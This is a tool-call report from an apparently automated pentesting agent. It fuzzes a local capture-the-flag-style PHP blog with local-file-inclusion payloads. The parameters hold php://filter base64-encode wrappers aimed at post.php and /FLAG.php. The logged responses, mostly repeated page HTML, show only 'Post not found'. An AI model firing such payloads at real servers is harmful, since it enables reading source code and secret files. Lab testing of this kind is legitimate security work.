# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MrBl74TkRTMAqYmoA4z0nb9x1G
- **Identifier**: lfi_baseline_and_filter_post

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 4
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 4
method: GET
query:
    id: '{{list::row(EternalBlue.php|php://filter/read=convert.base64-encode/resource=post.php|php://filter/read=convert.base64-encode/resource=/var/www/html/post.php|php://filter/read=convert.base64-encode/resource=/FLAG.php)}}'
redirect-times: 3
runtime_id: 97428a75-da32-4d89-9b5d-e26ca6b0462c
timeout: 10
url: http://127.0.0.1:32857/post.php
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 7322,
      "duration_ms": 4,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/post.php?id=EternalBlue.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /post.php?id=EternalBlue.php HTTP/1.1\r\nHost: 127.0.0.1:32857\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 197,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:22:36 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 7322\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF8\"\u003e\n    \u003ctitle\u003eEncoder64 Blog | EternalBlue: Understanding the Exploit\u003c/title\u003e\n    \u003clink href=\"https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003c!-- Navigation Bar --\u003e\n    \u003cnav class=\"navbar navbar-expand-lg navbar-light bg-light\"\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003c!-- Navbar content split into two halves with flexbox --\u003e\n        \u003cdiv class=\"d-flex justify-content-between w-100\"\u003e\n            \u003c!-- Left side with \"Encoder64 Blog\" --\u003e\n            \u003ca class=\"navbar-brand\" href=\"/index.php\"\u003eEncoder64 Blog\u003c/a\u003e\n\n            \u003c!-- Right side with navigation links and toggler button --\u003e\n            \u003cdiv\u003e\n                \u003cbutton class=\"navbar-toggler\" type=\"button\" data-bs-toggle=\"collapse\" data-bs-target=\"#navbarNavAltMarkup\" aria-controls=\"navbarNavAltMarkup\" aria-expanded=\"false\" aria-label=\"Toggle navigation\"\u003e\n                    \u003cspan class=\"navbar-toggler-icon\"\u003e\u003c/span\u003e\n                \u003c/button\u003e\n                \u003cdiv class=\"collapse navbar-collapse justify-content-end\" id=\"navbarNavAltMarkup\"\u003e\n                    \u003cdiv class=\"navbar-nav\"\u003e\n                        \u003ca class=\"nav-link active\" aria-current=\"page\" href=\"/index.php\"\u003eHome\u003c/a\u003e\n                        \u003ca class=\"nav-link\" href=\"/about.php\"\u003eAbout\u003c/a\u003e\n                        \u003ca class=\"nav-link\" href=\"/contact.php\"\u003eContact\u003c/a\u003e\n                    \u003c/div\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/nav\u003e\n\n    \u003c!-- Header with Featured Post --\u003e\n    \u003cheader class=\"py-5 bg-light border-bottom mb-4\"\u003e\n        \u003cdiv class=\"container\"\u003e\n            \u003cdiv class=\"text-center my-5\"\u003e\n                \u003ch1 class=\"fw-bolder\"\u003e\n                    EternalBlue: Understanding the Exploit                \u003c/h1\u003e\n                \u003cp class=\"lead mb-3\"\u003e\n                    Understanding the Exploit                \u003c/p\u003e\n            \u003c/div\u003e\n            \u003cdiv class=\"text-center mt-4\"\u003e\n                \u003ca href=\"index.php\" class=\"btn btn-primary btn-lg\"\u003eBack to Home\u003c/a\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/header\u003e\n\n    \u003c!-- Main Content Section --\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"row\"\u003e\n            \u003c!-- Blog Entries Column --\u003e\n            \u003cdiv class=\"col-md-8\"\u003e\n                \u003cdiv class=\"container mt-5\"\u003e\n    \u003cimg style=\"max-height: 600px;\" src=\"static/images/EternalBlue.webp\" class=\"img-fluid mb-4\"\u003e\n    \n    \u003ch2\u003eIntroduction to EternalBlue\u003c/h2\u003e\n    \u003cp\u003e\n        EternalBlue is a cyberattack exploit developed by the U.S. National Security Agency (NSA). It targets a vulnerability in Microsoft's implementation of the Server Message Block (SMB) protocol. This exploit became widely known when it was leaked by a group called the Shadow Brokers in April 2017.\n    \u003c/p\u003e\n\n    \u003ch2\u003eTechnical Overview\u003c/h2\u003e\n    \u003cp\u003e\n        The exploit takes advantage of a vulnerability in Windows systems in the SMBv1 server (MS17-010). By sending specially crafted packets, it is able to execute arbitrary code on the target machine, allowing full access. This is typically the first step in a multi-layered attack strategy that includes deploying ransomware or other malicious payloads.\n    \u003c/p\u003e\n    \u003cimg style=\"max-height: 600px;\" src=\"static/images/EternalBlue-3.webp\" class=\"img-fluid mb-4\"\u003e\n\n    \u003ch2\u003eImpact on Global Cybersecurity\u003c/h2\u003e\n    \u003cp\u003e\n        After the leak, EternalBlue was used to launch extensive cyberattacks, including the infamous WannaCry ransomware attack in May 2017. This attack affected over 200,000 computers across 150 countries, with total damages ranging into the billions of dollars. The exploit's ability to spread within networks without user interaction makes it particularly dangerous and effective as a tool for rapid dissemination of malware.\n    \u003c/p\u003e\n    \u003cimg style=\"max-height: 600px;\" src=\"static/images/EternalBlue-2.webp\" class=\"img-fluid mb-4\"\u003e\n\n    \u003ch2\u003eLegacy and Continued Relevance\u003c/h2\u003e\n    \u003cp\u003e\n        Despite patches being released by Microsoft, many unpatched systems are still vulnerable to EternalBlue, and it remains in use by cybercriminals. The legacy of EternalBlue highlights the importance of regular system updates and the potential dangers of stockpiling cyber weapons.\n    \u003c/p\u003e\n\u003c/div\u003e            \u003c/div\u003e\n\n            \u003c!-- Sidebar Widgets Column --\u003e\n            \u003cdiv class=\"col-md-4\"\u003e\n    \u003c!-- Search Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eSearch\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003cdiv class=\"input-group\"\u003e\n                \u003cinput type=\"text\" class=\"form-control\" placeholder=\"Search for...\"\u003e\n                \u003cspan class=\"input-group-append\"\u003e\n                    \u003cbutton class=\"btn btn-secondary\" type=\"button\"\u003eGo!\u003c/button\u003e\n                \u003c/span\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\n    \u003c!-- Categories Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eCategories\u003c/h5\u003e\n        \u003cdiv class=\"card-",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-446779747.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:22:36 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 7322\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF8\"\u003e\n    \u003ctitle\u003eEncoder64 Blog | EternalBlue: Understanding the Exploit\u003c/title\u003e\n    \u003clink href=\"https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003c!-- Navigation Bar --\u003e\n    \u003cnav class=\"navbar navbar-expand-lg navbar-light bg-light\"\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003c!-- Navbar content split into two halves with flexbox --\u003e\n        \u003cdiv class=\"d-flex justify-content-between w-100\"\u003e\n            \u003c!-- Left side with \"Encoder64 Blog\" --\u003e\n            \u003ca class=\"navbar-brand\" href=\"/index.php\"\u003eEncoder64 Blog\u003c/a\u003e\n\n            \u003c!-- Right side with navigation links and toggler button --\u003e\n            \u003cdiv\u003e\n                \u003cbutton class=\"navbar-toggler\" type=\"button\" data-bs-toggle=\"collapse\" data-bs-target=\"#navbarNavAltMarkup\" aria-controls=\"navbarNavAltMarkup\" aria-expanded=\"false\" aria-label=\"Toggle navigation\"\u003e\n                    \u003cspan class=\"navbar-toggler-icon\"\u003e\u003c/span\u003e\n                \u003c/button\u003e\n                \u003cdiv class=\"collapse navbar-collapse justify-content-end\" id=\"navbarNavAltMarkup\"\u003e\n                    \u003cdiv class=\"navbar-nav\"\u003e\n                        \u003ca class=\"nav-link active\" aria-current=\"page\" href=\"/index.php\"\u003eHome\u003c/a\u003e\n                        \u003ca class=\"nav-link\" href=\"/about.php\"\u003eAbout\u003c/a\u003e\n                        \u003ca class=\"nav-link\" href=\"/contact.php\"\u003eContact\u003c/a\u003e\n                    \u003c/div\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/nav\u003e\n\n    \u003c!-- Header with Featured Post --\u003e\n    \u003cheader class=\"py-5 bg-light border-bottom mb-4\"\u003e\n        \u003cdiv class=\"container\"\u003e\n            \u003cdiv class=\"text-center my-5\"\u003e\n                \u003ch1 class=\"fw-bolder\"\u003e\n                    EternalBlue: Understanding the Exploit                \u003c/h1\u003e\n                \u003cp class=\"lead mb-3\"\u003e\n                    Understanding the Exploit                \u003c/p\u003e\n            \u003c/div\u003e\n            \u003cdiv class=\"text-center mt-4\"\u003e\n                \u003ca href=\"index.php\" class=\"btn btn-primary btn-lg\"\u003eBack to Home\u003c/a\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/header\u003e\n\n    \u003c!-- Main Content Section --\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"row\"\u003e\n            \u003c!-- Blog Entries Column --\u003e\n            \u003cdiv class=\"col-md-8\"\u003e\n                \u003cdiv class=\"container mt-5\"\u003e\n    \u003cimg style=\"max-height: 600px;\" src=\"static/images/EternalBlue.webp\" class=\"img-fluid mb-4\"\u003e\n    \n    \u003ch2\u003eIntroduction to EternalBlue\u003c/h2\u003e\n    \u003cp\u003e\n        EternalBlue is a cyberattack exploit developed by the U.S. National Security Agency (NSA). It targets a vulnerability in Microsoft's implementation of the Server Message Block (SMB) protocol. This exploit became widely known when it was leaked by a group called the Shadow Brokers in April 2017.\n    \u003c/p\u003e\n\n    \u003ch2\u003eTechnical Overview\u003c/h2\u003e\n    \u003cp\u003e\n        The exploit takes advantage of a vulnerability in Windows systems in the SMBv1 server (MS17-010). By sending specially crafted packets, it is able to execute arbitrary code on the target machine, allowing full access. This is typically the first step in a multi-layered attack strategy that includes deploying ransomware or other malicious payloads.\n    \u003c/p\u003e\n    \u003cimg style=\"max-height: 600px;\" src=\"static/images/EternalBlue-3.webp\" class=\"img-fluid mb-4\"\u003e\n\n    \u003ch2\u003eImpact on Global Cybersecurity\u003c/h2\u003e\n    \u003cp\u003e\n        After the leak, EternalBlue was used to launch extensive cyberattacks, including the infamous WannaCry ransomware attack in May 2017. This attack affected over 200,000 computers across 150 countries, with total damages ranging into the billions of dollars. The exploit's ability to spread within networks without user interaction makes it particularly dangerous and effective as a tool for rapid dissemination of malware.\n    \u003c/p\u003e\n    \u003cimg style=\"max-height: 600px;\" src=\"static/images/EternalBlue-2.webp\" class=\"img-fluid mb-4\"\u003e\n\n    \u003ch2\u003eLegacy an",
      "response_received": true,
      "response_size": 7521,
      "response_truncated": true,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32857/post.php?id=EternalBlue.php"
    },
    {
      "artifact_error": null,
      "body_size": 5326,
      "duration_ms": 25,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3Dpost.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3Dpost.php HTTP/1.1\r\nHost: 127.0.0.1:32857\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 253,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:22:36 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 5326\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF8\"\u003e\n    \u003ctitle\u003eEncoder64 Blog | Post not found\u003c/title\u003e\n    \u003clink href=\"https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003c!-- Navigation Bar --\u003e\n    \u003cnav class=\"navbar navbar-expand-lg navbar-light bg-light\"\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003c!-- Navbar content split into two halves with flexbox --\u003e\n        \u003cdiv class=\"d-flex justify-content-between w-100\"\u003e\n            \u003c!-- Left side with \"Encoder64 Blog\" --\u003e\n            \u003ca class=\"navbar-brand\" href=\"/index.php\"\u003eEncoder64 Blog\u003c/a\u003e\n\n            \u003c!-- Right side with navigation links and toggler button --\u003e\n            \u003cdiv\u003e\n                \u003cbutton class=\"navbar-toggler\" type=\"button\" data-bs-toggle=\"collapse\" data-bs-target=\"#navbarNavAltMarkup\" aria-controls=\"navbarNavAltMarkup\" aria-expanded=\"false\" aria-label=\"Toggle navigation\"\u003e\n                    \u003cspan class=\"navbar-toggler-icon\"\u003e\u003c/span\u003e\n                \u003c/button\u003e\n                \u003cdiv class=\"collapse navbar-collapse justify-content-end\" id=\"navbarNavAltMarkup\"\u003e\n                    \u003cdiv class=\"navbar-nav\"\u003e\n                        \u003ca class=\"nav-link active\" aria-current=\"page\" href=\"/index.php\"\u003eHome\u003c/a\u003e\n                        \u003ca class=\"nav-link\" href=\"/about.php\"\u003eAbout\u003c/a\u003e\n                        \u003ca class=\"nav-link\" href=\"/contact.php\"\u003eContact\u003c/a\u003e\n                    \u003c/div\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/nav\u003e\n\n    \u003c!-- Header with Featured Post --\u003e\n    \u003cheader class=\"py-5 bg-light border-bottom mb-4\"\u003e\n        \u003cdiv class=\"container\"\u003e\n            \u003cdiv class=\"text-center my-5\"\u003e\n                \u003ch1 class=\"fw-bolder\"\u003e\n                    Post not found                \u003c/h1\u003e\n                \u003cp class=\"lead mb-3\"\u003e\n                    --                \u003c/p\u003e\n            \u003c/div\u003e\n            \u003cdiv class=\"text-center mt-4\"\u003e\n                \u003ca href=\"index.php\" class=\"btn btn-primary btn-lg\"\u003eBack to Home\u003c/a\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/header\u003e\n\n    \u003c!-- Main Content Section --\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"row\"\u003e\n            \u003c!-- Blog Entries Column --\u003e\n            \u003cdiv class=\"col-md-8\"\u003e\n                            \u003c/div\u003e\n\n            \u003c!-- Sidebar Widgets Column --\u003e\n            \u003cdiv class=\"col-md-4\"\u003e\n    \u003c!-- Search Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eSearch\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003cdiv class=\"input-group\"\u003e\n                \u003cinput type=\"text\" class=\"form-control\" placeholder=\"Search for...\"\u003e\n                \u003cspan class=\"input-group-append\"\u003e\n                    \u003cbutton class=\"btn btn-secondary\" type=\"button\"\u003eGo!\u003c/button\u003e\n                \u003c/span\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\n    \u003c!-- Categories Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eCategories\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003cdiv class=\"row\"\u003e\n                \u003cdiv class=\"col-lg-6\"\u003e\n                    \u003cul class=\"list-unstyled mb-0\"\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eWeb Design\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eHTML\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eFreebies\u003c/a\u003e\u003c/li\u003e\n                    \u003c/ul\u003e\n                \u003c/div\u003e\n                \u003cdiv class=\"col-lg-6\"\u003e\n                    \u003cul class=\"list-unstyled mb-0\"\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eJavaScript\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eCSS\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eTutorials\u003c/a\u003e\u003c/li\u003e\n                    \u003c/ul\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\n    \u003c!-- Side Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eLive Visitors\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003ch6\u003eCurrent Live Visitors: \u003cspan id=\"visitorCount\"\u003e0\u003c/span\u003e\u003c/h6\u003e\n            \u003cp\u003eTop Countries:\u003c/p\u003e\n            \u003cul id=\"visitorCountries\"\u003e\n            \u003c/ul\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/div\u003e\n\n\u003cscript type=\"text/javascript\"\u003e\n    document.addEventListener('DOMContentLoaded', function() {\n        const countries = [\"Argentina\", \"Poland\", \"USA\", \"Canada\", \"Brazil\", \"India\", \"Germany\", \"France\", \"Australia\", \"Japan\", \"South Korea\", \"South Africa\"];\n        \n        function updateVisitors() {\n            const visitorCount = Math.floor(Math.random() * 500) + 100;\n            document.getElementById('visitorCount').innerText = visitorCount;\n            const selectedCountries = [];\n            for (let i = 0; i \u003c 3; i++) {\n                const index = Math.floor(Math.random() * countries.length);\n                if (!selectedCountries.includes(countries[index])) {\n                    selectedCountries.push(countries[index]);\n                }\n            }\n            const ul = document.getElementById('visitorCountries');\n            ul.innerHTML = \"\";\n            selectedCountries.forEach(country =\u003e {\n                const li = ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4179418900.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:22:36 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 5326\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF8\"\u003e\n    \u003ctitle\u00

... [truncated 11386 tokens, 75329 bytes and 646 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/nav\u003e\n\n    \u003c!-- Header with Featured Post --\u003e\n    \u003cheader class=\"py-5 bg-light border-bottom mb-4\"\u003e\n        \u003cdiv class=\"container\"\u003e\n            \u003cdiv class=\"text-center my-5\"\u003e\n                \u003ch1 class=\"fw-bolder\"\u003e\n                    Post not found                \u003c/h1\u003e\n                \u003cp class=\"lead mb-3\"\u003e\n                    --                \u003c/p\u003e\n            \u003c/div\u003e\n            \u003cdiv class=\"text-center mt-4\"\u003e\n                \u003ca href=\"index.php\" class=\"btn btn-primary btn-lg\"\u003eBack to Home\u003c/a\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/header\u003e\n\n    \u003c!-- Main Content Section --\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"row\"\u003e\n            \u003c!-- Blog Entries Column --\u003e\n            \u003cdiv class=\"col-md-8\"\u003e\n                            \u003c/div\u003e\n\n            \u003c!-- Sidebar Widgets Column --\u003e\n            \u003cdiv class=\"col-md-4\"\u003e\n    \u003c!-- Search Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eSearch\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003cdiv class=\"input-group\"\u003e\n                \u003cinput type=\"text\" class=\"form-control\" placeholder=\"Search for...\"\u003e\n                \u003cspan class=\"input-group-append\"\u003e\n                    \u003cbutton class=\"btn btn-secondary\" type=\"button\"\u003eGo!\u003c/button\u003e\n                \u003c/span\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\n    \u003c!-- Categories Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eCategories\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003cdiv class=\"row\"\u003e\n                \u003cdiv class=\"col-lg-6\"\u003e\n                    \u003cul class=\"list-unstyled mb-0\"\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eWeb Design\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eHTML\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eFreebies\u003c/a\u003e\u003c/li\u003e\n                    \u003c/ul\u003e\n                \u003c/div\u003e\n                \u003cdiv class=\"col-lg-6\"\u003e\n                    \u003cul class=\"list-unstyled mb-0\"\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eJavaScript\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eCSS\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eTutorials\u003c/a\u003e\u003c/li\u003e\n                    \u003c/ul\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\n    \u003c!-- Side Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eLive Visitors\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003ch6\u003eCurrent Live Visitors: \u003cspan id=\"visitorCount\"\u003e0\u003c/span\u003e\u003c/h6\u003e\n            \u003cp\u003eTop Countries:\u003c/p\u003e\n            \u003cul id",
      "response_received": true,
      "response_size": 5525,
      "response_truncated": true,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32857/post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3D%2FFLAG.php"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-402916260.txt",
  "request_completed_count": 4,
  "request_count": 4,
  "request_sent_count": 4,
  "response_received_count": 4,
  "status_code_distribution": {
    "200": 4
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 4 requests, concurrent=4 ===
[info] [1/4] http://127.0.0.1:32857/post.php?id=EternalBlue.php -> status=200, body=7322 bytes, duration=4ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/4] http://127.0.0.1:32857/post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3D%2FFLAG.php -> status=200, body=5326 bytes, duration=13ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/4] http://127.0.0.1:32857/post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3D%2Fvar%2Fwww%2Fhtml%2Fpost.php -> status=200, body=5326 bytes, duration=20ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/4] http://127.0.0.1:32857/post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3Dpost.php -> status=200, body=5326 bytes, duration=25ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-402916260.txt
[info] === Batch Request Summary ===
Total: 4, Sent: 4, Responses: 4, Filtered: 0, Transport errors: 0
Status distribution: map[200:4]

--- Request #1 ---
URL: http://127.0.0.1:32857/post.php?id=EternalBlue.php
Path: /post.php?id=EternalBlue.php
HTTPS: false
Status: 200
Size: 7322 bytes
Duration: 4ms
request #1 packet (preview):
GET /post.php?id=EternalBlue.php HTTP/1.1
Host: 127.0.0.1:32857
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-446779747.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:22:36 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7322


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
    <div class="container">
        <!-- Navbar content split into two halves with flexbox -->
        <div class="d-flex justify-content-between w-100">
            <!-- Left side with "Encoder64 Blog" -->
            <a class="navbar-brand" href="/index.php">Encoder64 Blog</a>

            <!-- Right side with navigation links and toggler button -->
            <div>
                <button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-target="#navbarNavAltMarkup" aria-controls="navbarNavAltMarkup" aria-expanded="false" aria-label="Toggle navigation">
                    <span class="navbar-toggler-icon"></span>
                </button>
                <div class="collapse navbar-collapse justify-content-end" id="navbarNavAltMarkup">
                    <div class="navbar-nav">
                        <a class="nav-link active" aria-current="page" href="/index.php">Home</a>
                        <a class="nav-link" href="/about.php">About</a>
                        <a class="nav-link" href="/contact.php">Contact</a>
                    </div>
                </div>
            </div>
        </div>
    </div>
</nav>

    <!-- Header with Featured Post -->
    <header class="py-5 bg-light border-bottom mb-4">
        <div class="container">
            <div class="text-center my-5">
                <h1 class="fw-bolder">
                    EternalBlue: Understanding the Exploit                </h1>
                <p class="lead mb-3">
                    Understanding the Exploit                </p>
            </div>
            <div class="text-center mt-4">
                <a href="index.php" class="btn btn-primary btn-lg">Back to Home</a>
            </div>
        </div>
    </header>

    <!-- Main Content Section -->
    <div class="container">
        <div class="row">
            <!-- Blog Entries Column -->
            <div class="col-md-8">
                <div class="container mt-5">
    <img style="max-height: 600px;" src="static/images/EternalBlue.webp" class="img-fluid mb-4">
    
    <h2>Introduction to EternalBlue</h2>
    <p>
        EternalBlue is a cyberattack exploit developed by the U.S. National Security Agency (NSA). It targets a vulnerability in Microsoft's implementation of the Server Message Block (SMB) protocol. This exploit became widely known when it was leaked by a group called the Shadow Brokers in April 2017.
    </p>

    <h2>Technical Overview</h2>
    <p>
        The exploit takes advantage of a vulnerability in Windows systems in the SMBv1 server (MS17-010). By sending specially crafted packets, it is able to execute arbitrary code on the target machine, allowing full access. This is typically the first step in a multi-layered attack strategy that includes deploying ransomware or other malicious payloads.
    </p>
    <img style="max-height: 600px;" src="static/images/EternalBlue-3.webp" class="img-fluid mb-4">

    <h2>Impact on Global Cybersecurity</h2>
    <p>
        After the leak, EternalBlue was used to launch extensive cyberattacks, including the infamous WannaCry ransomware attack in May 2017. This attack affected over 200,000 computers across 150 countries, with total damages ranging into the billions of dollars. The exploit's ability to spread within networks without user interaction makes it particularly dangerous and effective as a tool for rapid dissemination of malware.
    </p>
    <img style="max-height: 600px;" src="static/images/EternalBlue-2.webp" class="img-fluid mb-4">

    <h2>Legacy an

--- Request #2 ---
URL: http://127.0.0.1:32857/post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3Dpost.php
Path: /post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3Dpost.php
